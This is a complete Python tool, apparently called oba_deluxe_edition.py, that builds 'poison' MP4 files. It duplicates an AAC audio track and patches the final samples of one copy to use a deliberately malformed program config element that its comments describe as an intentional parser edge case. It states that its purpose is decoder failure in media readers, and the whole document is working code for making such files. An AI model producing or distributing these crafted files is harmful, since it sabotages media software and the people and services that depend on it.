#!/usr/bin/env python3
"""Duplicate a selected AAC track and patch its final audio samples.

The original audio packets are unchanged. The selected track switches to a
side-channel PCE for its last TAIL_SAMPLES samples; its clean copy is inserted
after it, and other tracks are preserved. No FFmpeg dependency at runtime.
AAC-LC and explicit HE-AAC with AAC-LC core use separate signaling.
HE-AACv2 is unsupported.
Compatibility and the exact decoder failure depend on the source and reader.
"""

import copy
import os
import struct
import sys
import traceback
from pathlib import Path

TAIL_SAMPLES = 8
MAX_MOOV_BYTES = 256 * 1024 * 1024
MAX_AUDIO_SAMPLES = 5_000_000
CONTAINERS = {b'moov', b'trak', b'edts', b'mdia', b'minf', b'stbl', b'dinf'}
SAMPLE_RATES = (96000, 88200, 64000, 48000, 44100, 32000, 24000,
                22050, 16000, 12000, 11025, 8000, 7350)


class PoisonError(Exception):
    """Expected unsupported or malformed source."""


def log(level, msg):
    prefixes = {'INFO': '[*]', 'SUCCESS': '[+]', 'WARN': '[!]', 'ERROR': '[-]'}
    print(f"{prefixes.get(level, '[*]')} {msg}")


class Box:
    def __init__(self, kind, payload=b'', children=None, extended=False):
        self.kind = kind
        self.payload = payload
        self.children = children
        self.extended = extended

    def encode(self):
        body = (b''.join(x.encode() for x in self.children)
                if self.children is not None else self.payload)
        n = len(body) + 8
        if self.extended or n > 0xffffffff:
            return struct.pack('>I4sQ', 1, self.kind, len(body) + 16) + body
        return struct.pack('>I4s', n, self.kind) + body


def parse_boxes(data, start=0, end=None):
    if end is None:
        end = len(data)
    boxes = []
    while start < end:
        if start + 8 > end:
            raise PoisonError(f'Truncated box header at {start}')
        size, kind = struct.unpack_from('>I4s', data, start)
        extended, header = size == 1, 8
        if size == 1:
            if start + 16 > end:
                raise PoisonError('Truncated extended size')
            size = struct.unpack_from('>Q', data, start + 8)[0]
            header = 16
        elif size == 0:
            size = end - start
        if size < header or start + size > end:
            raise PoisonError(f'Invalid {kind!r} box at {start}')
        a, b = start + header, start + size
        children = parse_boxes(data, a, b) if kind in CONTAINERS else None
        boxes.append(Box(kind, data[a:b] if children is None else b'', children, extended))
        start = b
    return boxes


def walk(boxes):
    for box in boxes:
        yield box
        if box.children is not None:
            yield from walk(box.children)


def child(parent, kind, required=True):
    matches = [b for b in parent.children or [] if b.kind == kind]
    if len(matches) > 1 or (required and len(matches) != 1):
        raise PoisonError(f'Expected {"one" if required else "at most one"} {kind!r} in {parent.kind!r}')
    return matches[0] if matches else None


def read_top(path):
    filesize = path.stat().st_size
    result = []
    with path.open('rb') as file:
        off = 0
        while off < filesize:
            if off + 8 > filesize:
                raise PoisonError('Truncated top-level box')
            file.seek(off)
            raw = file.read(8)
            length, kind = struct.unpack('>I4s', raw)
            zero = length == 0
            header = 8
            if length == 1:
                v = file.read(8)
                if len(v) != 8:
                    raise PoisonError('Truncated extended top-level box')
                length = struct.unpack('>Q', v)[0]
                header = 16
            elif zero:
                length = filesize - off
            if length < header or off + length > filesize:
                raise PoisonError(f'Invalid top-level {kind!r} at {off}')
            if zero and length > 0xffffffff:
                raise PoisonError('Cannot safely extend size-zero box above 4 GiB')
            result.append(dict(pos=off, kind=kind, size=length, header=header, zero=zero))
            off += length
    return result, filesize


def descriptor(data, pos, limit):
    if pos >= limit:
        raise PoisonError('Missing MPEG-4 descriptor')
    tag = data[pos]
    pos += 1
    size = 0
    for _ in range(4):
        if pos >= limit:
            raise PoisonError('Truncated descriptor size')
        byte = data[pos]
        pos += 1
        size = (size << 7) | (byte & 0x7f)
        if byte & 0x80 == 0:
            break
    else:
        raise PoisonError('Invalid descriptor size')
    if pos + size > limit:
        raise PoisonError('Descriptor exceeds parent')
    return tag, pos, pos + size


def make_descriptor(tag, payload):
    n = len(payload)
    if n >= 1 << 28:
        raise PoisonError('Descriptor too large')
    # Fixed four-byte MPEG-4 descriptor length, matching oba_sl_sr.py.
    return bytes([tag, 0x80 | (n >> 21 & 127), 0x80 | (n >> 14 & 127),
                  0x80 | (n >> 7 & 127), n & 127]) + payload


def original_pce_asc(config):
    """Original aac_lc_dual_audio_pce.py AAC-LC stereo patch."""
    bits = ''.join(f'{b:08b}' for b in config)
    if len(bits) < 16:
        raise PoisonError('Truncated AAC-LC AudioSpecificConfig')
    aot = int(bits[:5], 2)
    sf_idx = int(bits[5:9], 2)
    ch = int(bits[9:13], 2)
    if aot != 2 or ch != 2 or sf_idx >= len(SAMPLE_RATES) or bits[13:16] != '000':
        raise PoisonError('Requires ordinary AAC-LC stereo (AOT 2), 1024-sample frames')
    extra = bits[16:]
    if '1' in extra:
        if (len(extra) < 17 or int(extra[:11], 2) != 0x2b7
                or int(extra[11:16], 2) != 5 or extra[16] != '0'
                or '1' in extra[17:]):
            raise PoisonError('SBR/PS or other AAC extensions are not supported')

    fields = [
        (2,5), (sf_idx,4), (0,4),
        (0,1), (0,1), (0,1),
        (0,4), (1,2), (sf_idx,4),
        (0,4), (1,4), (0,4),
        (0,2), (0,3), (0,4),
        (0,1), (0,1), (0,1),
        (1,1), (0,4),
    ]
    value = ''.join(f'{v:0{width}b}' for v,width in fields)
    value += '0' * (-len(value) % 8) + '00000000'
    return 'AAC-LC', int(value, 2).to_bytes(len(value)//8,'big')


def pce_asc(config):
    """Construct a side-channel PCE, preserving original AAC/SBR/PS signaling.

    AAC-LC and explicit HE-AAC with AAC-LC core are supported for standard
    channel configurations 1..7. Mono uses two SCE references to tag zero as
    an intentional parser edge case. Actual decoder behavior is reader-dependent.
    """
    try:
        return original_pce_asc(config)
    except PoisonError:
        pass
    bits = ''.join(f'{b:08b}' for b in config)
    pos = 0
    def read(n, label):
        nonlocal pos
        if pos+n > len(bits):
            raise PoisonError(f'Truncated AAC config: {label}')
        value = int(bits[pos:pos+n], 2)
        pos += n
        return value
    def object_type():
        v = read(5, 'audioObjectType')
        return 32 + read(6, 'extended audioObjectType') if v == 31 else v
    def frequency():
        idx = read(4, 'sampling frequency index')
        if idx == 15:
            raise PoisonError('Explicit AAC sample rates are unsupported in PCE')
        if idx >= len(SAMPLE_RATES):
            raise PoisonError('Reserved AAC sample rate')
        return idx
    outer_aot = object_type()
    if outer_aot == 29:
        raise PoisonError('HE-AACv2 is unsupported')
    core_rate = frequency()
    channel_pos = pos
    channels = read(4, 'channel configuration')
    if channels not in range(1,8):
        raise PoisonError('AAC channel configuration 0 or above 7 is unsupported')
    profile = {2:'AAC-LC',5:'HE-AAC'}.get(outer_aot)
    if profile is None:
        raise PoisonError(f'Unsupported AAC audioObjectType {outer_aot}')
    if outer_aot == 5:
        frequency()  # extension/output sampling rate; original bits are retained
        core_aot = object_type()
    else:
        core_aot = outer_aot
    if core_aot != 2:
        raise PoisonError(f'Unsupported AAC core object type {core_aot}; AAC-LC required')
    read(1, 'frameLengthFlag')
    if read(1, 'dependsOnCoreCoder'):
        read(14, 'coreCoderDelay')
    if read(1, 'extensionFlag'):
        if read(1, 'extensionFlag3'):
            raise PoisonError('Unsupported AAC GA extensionFlag3')
    ga_end = pos
    # A PS sync extension also signals HE-AACv2, even if the outer AOT is 2/5.
    ps_sync_present = format(0x548, '011b') + '1'
    if ps_sync_present in bits[ga_end:]:
        raise PoisonError('HE-AACv2 (PS extension) is unsupported')
    # PCE element type/tag order for standard AAC channel configurations.
    # The side-only map is the deliberate condition used by this patch.
    maps = {
        1: ([(0,0),(0,0)], []),
        2: ([(1,0)], []),
        3: ([(0,0),(1,0)], []),
        4: ([(0,0),(1,0),(0,1)], []),
        5: ([(0,0),(1,0),(1,1)], []),
        6: ([(0,0),(1,0),(1,1)], [0]),
        7: ([(0,0),(1,0),(1,1),(1,2)], [0]),
    }
    side, lfe = maps[channels]
    def put(value, width):
        return format(value, '0' + str(width) + 'b')
    # Start with the original ASC header and GASpecificConfig, replacing only
    # channelConfiguration. Insert a PCE, then retain any sync extension.
    result = bits[:channel_pos] + '0000' + bits[channel_pos+4:ga_end]
    fields = [(0,4),(1,2),(core_rate,4),  # PCE id, LC profile, core rate
              (0,4),(len(side),4),(0,4), # front, side, back element counts
              (len(lfe),2),(0,3),(0,4),  # LFE, assoc, coupling
              (0,1),(0,1),(0,1)]         # mixdown flags
    for value,width in fields:
        result += put(value,width)
    for is_cpe,tag in side:
        result += put(is_cpe,1)+put(tag,4)
    for tag in lfe:
        result += put(tag,4)
    result += '0' * (-len(result) % 8) + '00000000' # align, comment length=0
    suffix = bits[ga_end:]
    # Keep the exact previously validated LC-stereo ASC bytes for inputs the
    # original script accepted, including an explicit "SBR absent" extension.
    legacy_lc = (outer_aot == 2 and channels == 2 and bits[13:16] == '000'
                 and ('1' not in bits[16:] or
                      (len(bits[16:]) >= 17 and int(bits[16:27], 2) == 0x2b7
                       and int(bits[27:32], 2) == 5 and bits[32] == '0'
                       and '1' not in bits[33:])))
    if not legacy_lc:
        result += suffix
    result += '0' * (-len(result) % 8)
    return profile, int(result,2).to_bytes(len(result)//8,'big')


def patch_esds(payload):
    if len(payload) < 4 or payload[:4] != b'\x00\x00\x00\x00':
        raise PoisonError('Expected version 0 esds')
    tag, st, end = descriptor(payload, 4, len(payload))
    if tag != 3 or end-st < 3 or payload[st+2] != 0:
        raise PoisonError('Unsupported ES_Descriptor or flags')
    cursor = st + 3
    parts = []
    configs = []
    while cursor < end:
        tag, a, z = descriptor(payload, cursor, end)
        if tag != 4:
            parts.append(payload[cursor:z])
        else:
            if z-a < 13 or payload[a] != 0x40:
                raise PoisonError('Expected MPEG-4 Audio DecoderConfigDescriptor')
            cp = a+13
            dcd_parts = []
            while cp < z:
                inner_tag, x, y = descriptor(payload, cp, z)
                if inner_tag == 5:
                    codec, patched_asc = pce_asc(payload[x:y])
                    configs.append((codec, payload[x:y], patched_asc))
                    dcd_parts.append(make_descriptor(5, patched_asc))
                else:
                    dcd_parts.append(payload[cp:y])
                cp = y
            parts.append(make_descriptor(4, payload[a:a+13] + b''.join(dcd_parts)))
        cursor = z
    if len(configs) != 1:
        raise PoisonError('Expected one AudioSpecificConfig')
    return (payload[:4] + make_descriptor(3, payload[st:st+3] + b''.join(parts))
            + payload[end:], configs[0])


def patch_sample_description(stbl):
    sd = child(stbl, b'stsd')
    data = sd.payload
    if len(data) < 8 or data[:4] != b'\0'*4 or struct.unpack_from('>I',data,4)[0] != 1:
        raise PoisonError('Selected audio track must have exactly one stsd entry')
    entry = data[8:]
    if (len(entry) < 36 or entry[4:8] != b'mp4a'
            or struct.unpack_from('>I',entry)[0] != len(entry)
            or entry[16:18] != b'\0\0'):
        raise PoisonError('Expected version-0 unencrypted mp4a sample entry')
    entry_channels = struct.unpack_from('>H', entry, 24)[0]
    if not 1 <= entry_channels <= 8:
        raise PoisonError(f'Unsupported mp4a channel count: {entry_channels}')
    children = parse_boxes(entry, 36, len(entry))
    candidates = [x for x in children if x.kind == b'esds']
    if len(candidates) != 1 or any(x.kind in (b'wave', b'sinf') for x in children):
        raise PoisonError('Expected one direct esds, no encryption')
    candidates[0].payload, config = patch_esds(candidates[0].payload)
    alternate = bytearray(entry[:36] + b''.join(c.encode() for c in children))
    struct.pack_into('>I',alternate,0,len(alternate))
    sd.payload = data[:4] + struct.pack('>I',2) + entry + alternate
    return config


def fullbox_version(data, label):
    if len(data) < 4 or data[0] not in (0,1):
        raise PoisonError(f'Invalid {label} version')
    return data[0]


def track_id(tr):
    p = child(tr,b'tkhd').payload
    off = 20 if fullbox_version(p,'tkhd') else 12
    if len(p) < off+4:
        raise PoisonError('Truncated tkhd')
    return struct.unpack_from('>I',p,off)[0]


def set_track_id(tr, value):
    tk = child(tr,b'tkhd')
    p = bytearray(tk.payload)
    off = 20 if fullbox_version(p,'tkhd') else 12
    struct.pack_into('>I',p,off,value)
    tk.payload = bytes(p)


def sample_sizes(stbl):
    stsz, stz2 = child(stbl,b'stsz',False),child(stbl,b'stz2',False)
    if (stsz is None) == (stz2 is None):
        raise PoisonError('Expected stsz or stz2')
    box = stsz or stz2
    p = box.payload
    if len(p) < 12 or p[0] != 0:
        raise PoisonError('Invalid sample sizes')
    if stsz:
        fixed, n = struct.unpack_from('>II',p,4)
        if not n or n > MAX_AUDIO_SAMPLES or len(p) != (12 if fixed else 12+4*n):
            raise PoisonError('Invalid stsz entries')
        result = [fixed]*n if fixed else list(struct.unpack_from(f'>{n}I',p,12))
    else:
        field, n = p[7],struct.unpack_from('>I',p,8)[0]
        if not n or n > MAX_AUDIO_SAMPLES or field not in (4,8,16) or len(p) != 12+(n*field+7)//8:
            raise PoisonError('Invalid stz2 entries')
        if field == 4:
            result = [(p[12+i//2] >> (4 if i%2==0 else 0)) & 15 for i in range(n)]
        elif field == 8:
            result = list(p[12:])
        else:
            result = list(struct.unpack_from(f'>{n}H',p,12))
    if any(not x for x in result):
        raise PoisonError('Zero-sized audio sample')
    return result


def table_entries(box, width, label):
    p = box.payload
    if len(p) < 8 or p[0] != 0:
        raise PoisonError(f'Invalid {label} table version')
    n = struct.unpack_from('>I',p,4)[0]
    if len(p) != 8+n*width:
        raise PoisonError(f'Invalid {label} table size')
    return n


def read_chunks(stbl, sizes, mdat_ranges):
    co, co64 = child(stbl,b'stco',False), child(stbl,b'co64',False)
    if (co is None) == (co64 is None):
        raise PoisonError('Expected stco or co64')
    offsets = co or co64
    width = 4 if co else 8
    n = table_entries(offsets,width,'chunk offsets')
    if not n:
        raise PoisonError('Empty chunk offsets')
    fmt = 'I' if co else 'Q'
    offset_values = struct.unpack_from(f'>{n}{fmt}',offsets.payload,8)
    sc = child(stbl,b'stsc')
    k = table_entries(sc,12,'sample-to-chunk')
    rows = [struct.unpack_from('>III',sc.payload,8+12*i) for i in range(k)]
    if (not rows or rows[0][0] != 1
            or any(c == 0 or desc != 1 for _,c,desc in rows)
            or any(a[0] >= b[0] for a,b in zip(rows,rows[1:]))
            or rows[-1][0] > n):
        raise PoisonError('Unsupported stsc entries: selected track must use description 1')
    index = row_id = 0
    chunks = []
    for num, off in enumerate(offset_values, 1):
        while row_id+1 < len(rows) and rows[row_id+1][0] <= num:
            row_id += 1
        samples_per_chunk = rows[row_id][1]
        if index + samples_per_chunk > len(sizes):
            raise PoisonError('Chunk count exceeds sample count')
        end = off + sum(sizes[index:index+samples_per_chunk])
        if not any(a <= off and end <= b for a,b in mdat_ranges):
            raise PoisonError('Audio chunk outside original mdat')
        chunks.append((off,index,samples_per_chunk))
        index += samples_per_chunk
    if index != len(sizes):
        raise PoisonError('Some audio samples lack chunk mapping')
    return offsets,sc,chunks


def patch_chunks(offsets, sc, chunks, sizes, tail):
    n = len(sizes)
    if not (1 <= tail < n):
        raise PoisonError(f'Not enough audio frames for tail of {tail} (source has {n})')
    cutoff = n-tail
    transformed = []
    for off, first, count in chunks:
        last = first+count
        if last <= cutoff:
            transformed.append((off,count,1))
        elif first >= cutoff:
            transformed.append((off,count,2))
        else:
            before = cutoff-first
            mid = off + sum(sizes[first:cutoff])
            transformed.append((off,before,1))
            transformed.append((mid,count-before,2))
    if not any(desc == 2 for _,_,desc in transformed):
        raise PoisonError('No chunks switched to alternate description')
    rebuilt = []
    for i,(_,count,desc) in enumerate(transformed,1):
        if not rebuilt or rebuilt[-1][1:] != (count,desc):
            rebuilt.append((i,count,desc))
    offsets_new = [off for off,_,_ in transformed]
    width64 = offsets.kind == b'co64' or max(offsets_new) > 0xffffffff
    offsets.kind = b'co64' if width64 else b'stco'
    fmt = 'Q' if width64 else 'I'
    offsets.payload = (offsets.payload[:4] + struct.pack('>I',len(offsets_new))
                       + struct.pack(f'>{len(offsets_new)}{fmt}',*offsets_new))
    sc.payload = (sc.payload[:4] + struct.pack('>I',len(rebuilt))
                  + b''.join(struct.pack('>III',*r) for r in rebuilt))
    return cutoff, len(transformed), bool(len(transformed) != len(chunks))


def confirm_self_contained(track):
    dinf = child(child(child(track,b'mdia'),b'minf'),b'dinf')
    dref = child(dinf,b'dref')
    p = dref.payload
    if len(p) < 8 or p[:4] != b'\0'*4:
        raise PoisonError('Unsupported dref version')
    refs = parse_boxes(p,8,len(p))
    if (len(refs) != struct.unpack_from('>I',p,4)[0]
            or not refs or any(r.kind != b'url ' or len(r.payload) < 4
                             or (int.from_bytes(r.payload[:4],'big') & 0xffffff) != 1
                             for r in refs)):
        raise PoisonError('External media references not supported')


def update_next_track_id(moov, value):
    mvhd = child(moov,b'mvhd')
    p = bytearray(mvhd.payload)
    off = 108 if fullbox_version(p,'mvhd') else 96
    if len(p) < off+4:
        raise PoisonError('Truncated mvhd next_track_ID')
    previous = struct.unpack_from('>I',p,off)[0]
    if previous != 0xffffffff:
        value = max(previous,value)
    if value > 0xffffffff:
        raise PoisonError('Track ID overflow')
    struct.pack_into('>I',p,off,value)
    mvhd.payload = bytes(p)


def write_output(src,dst,moov_info,new_moov,top,orig_stat):
    # Source bytes remain unchanged except the old moov type -> free; size-zero
    # top-level box sizes are made explicit so a newly appended moov is visible.
    substitutions = {moov_info['pos'] + 4: b'free'}
    for b in top:
        if b['zero']:
            substitutions[b['pos']] = struct.pack('>I',b['size'])
    dst.parent.mkdir(parents=True,exist_ok=True)
    created = False
    try:
        with src.open('rb') as inp,dst.open('xb') as out:
            created = True
            pos = 0
            for offset,replace in sorted(substitutions.items()):
                if offset < pos:
                    raise PoisonError('Overlapping box header modifications')
                left = offset-pos
                while left:
                    data = inp.read(min(left,1024*1024))
                    if not data:
                        raise PoisonError('Truncated input file')
                    out.write(data)
                    left -= len(data)
                old = inp.read(len(replace))
                if len(old) != len(replace):
                    raise PoisonError('Truncated input box')
                out.write(replace)
                pos = offset+len(replace)
            while True:
                buf = inp.read(1024*1024)
                if not buf:
                    break
                out.write(buf)
            now = os.fstat(inp.fileno())
            if now.st_size != orig_stat.st_size or now.st_mtime_ns != orig_stat.st_mtime_ns:
                raise PoisonError('Source changed during copy')
            out.write(new_moov)
    except Exception:
        if created:
            try:
                dst.unlink()
            except OSError:
                pass
        raise


def _build_poison_reproduction(src,dst,tail=TAIL_SAMPLES,audio_index=None):
    src,dst = Path(src),Path(dst)
    if not src.is_file():
        raise PoisonError(f'Input not found: {src}')
    if src.resolve() == dst.resolve() or dst.exists():
        raise PoisonError('Output must be a new, different file')
    if dst.suffix.lower() != '.mp4':
        raise PoisonError('Output extension must be .mp4')
    if tail < 1 or tail > 10000:
        raise PoisonError('Tail must be between 1 and 10000 frames')
    stat = src.stat()
    top, source_size = read_top(src)
    if source_size != stat.st_size:
        raise PoisonError('Input size changed')
    if any(x['kind'] in (b'moof',b'mfra',b'sidx',b'ssix') for x in top):
        raise PoisonError('Fragmented/indexed MP4 not supported')
    moovs = [x for x in top if x['kind']==b'moov']
    mdats = [x for x in top if x['kind']==b'mdat']
    if len(moovs) != 1 or not mdats:
        raise PoisonError('Expected one moov and one or more mdat')
    moov_info = moovs[0]
    if moov_info['size'] > MAX_MOOV_BYTES:
        raise PoisonError('moov exceeds size limit')
    with src.open('rb') as file:
        file.seek(moov_info['pos'])
        raw = file.read(moov_info['size'])
    if len(raw) != moov_info['size']:
        raise PoisonError('Truncated moov')
    moov = parse_boxes(raw)[0]
    forbidden = {b'mvex',b'pssh',b'senc',b'saio',b'saiz',b'iloc',
                 b'encv',b'enca',b'tenc',b'sinf'}
    bad = {b.kind for b in walk([moov])} & forbidden
    if bad:
        raise PoisonError(f'Unsupported fragmented/encrypted metadata: {sorted(bad)!r}')
    tracks = [t for t in moov.children or [] if t.kind == b'trak']
    ids = [track_id(t) for t in tracks]
    if not ids or len(ids) != len(set(ids)) or 0 in ids:
        raise PoisonError('Invalid/duplicate track IDs')
    audio = [t for t in tracks if child(child(t,b'mdia'),b'hdlr').payload[8:12] == b'soun']
    video = [t for t in tracks if child(child(t,b'mdia'),b'hdlr').payload[8:12] == b'vide']
    if not video:
        raise PoisonError('Expected MP4 with a video track')
    if not audio:
        raise PoisonError('No audio track found')
    if audio_index is not None:
        if not 0 <= audio_index < len(audio):
            raise PoisonError(f'Audio index {audio_index} invalid; input has {len(audio)} audio tracks')
        choices = [(audio_index,audio[audio_index])]
    else:
        choices = list(enumerate(audio))
    chosen = None
    original_choice = None
    chosen_error = []
    # Preserve the original script's selection when any track matches it.
    for i,t in choices:
        try:
            s = child(child(child(t,b'mdia'),b'minf'),b'stbl')
            probe = copy.deepcopy(s)
            config = patch_sample_description(probe)
            if chosen is None:
                chosen = (i,t,config)
            if original_choice is None:
                try:
                    entry_channels = struct.unpack_from('>H', child(s,b'stsd').payload, 32)[0]
                    if entry_channels == 2:
                        original_pce_asc(config[1])
                        original_choice = (i,t,config)
                except PoisonError:
                    pass
        except PoisonError as exc:
            chosen_error.append(f'Audio #{i}: {exc}')
    if original_choice is not None:
        chosen = original_choice
    if chosen is None:
        raise PoisonError('No supported audio track. ' + '; '.join(chosen_error))
    idx,selected,unused = chosen
    clean = copy.deepcopy(selected)
    confirm_self_contained(selected)
    stbl = child(child(child(selected,b'mdia'),b'minf'),b'stbl')
    sizes = sample_sizes(stbl)
    media_ranges = [(x['pos']+x['header'], x['pos']+x['size']) for x in mdats]
    offsets,sc,chunks = read_chunks(stbl,sizes,media_ranges)
    codec, orig_asc, alternate_asc = patch_sample_description(stbl)
    cutoff, total_chunks, split = patch_chunks(offsets,sc,chunks,sizes,tail)
    next_id = max(ids)+1
    if next_id >= 0xffffffff:
        raise PoisonError('No free track ID')
    set_track_id(clean,next_id)
    update_next_track_id(moov,next_id+1)
    at = moov.children.index(selected)+1
    moov.children.insert(at,clean)
    new_moov = moov.encode()
    write_output(src,dst,moov_info,new_moov,top,stat)
    log('SUCCESS', f'Saved: {dst} ({dst.stat().st_size} bytes)')
    log('INFO', f'Selected audio stream #{idx} of {len(audio)}: {codec}')
    log('INFO', f'esds AudioSpecificConfig: {orig_asc.hex(" ")} -> {alternate_asc.hex(" ")}')
    log('INFO', f'Last {tail}/{len(sizes)} original audio samples use stsd[2] side-channel PCE')
    log('INFO', f'Chunks: {len(chunks)} -> {total_chunks}; split at middle of chunk: {split}')
    log('INFO', f'Duplicated clean audio track, new track_ID={next_id}')
    log('INFO', f'All {len(video)} original video track(s) and encoded samples preserved')
    log('INFO', f'Total output audio tracks: {len(audio)+1}')
    return dst


# Set AUDIO_INDEX to a zero-based audio-track index to override automatic choice.
# Existing audio tracks are preserved; the selected track is duplicated.
AUDIO_INDEX = None

def build_poison_reproduction(input_file, output_file):
    """Public oba_sl_sr.py-compatible interface: return True/False, never raise."""
    try:
        _build_poison_reproduction(input_file, output_file, TAIL_SAMPLES, AUDIO_INDEX)
        return True
    except PoisonError as e:
        log('ERROR', f'{input_file}: {e}')
        return False
    except Exception as e:
        log('ERROR', f'{input_file}: unexpected {type(e).__name__}: {e}')
        log('ERROR', traceback.format_exc().strip().replace('\n','\n    '))
        return False

if __name__ == '__main__':
    if len(sys.argv) != 3:
        print('Usage: python oba_deluxe_edition.py <input.mp4> <output.mp4>', file=sys.stderr)
        sys.exit(1)
    sys.exit(0 if build_poison_reproduction(sys.argv[1], sys.argv[2]) else 1)
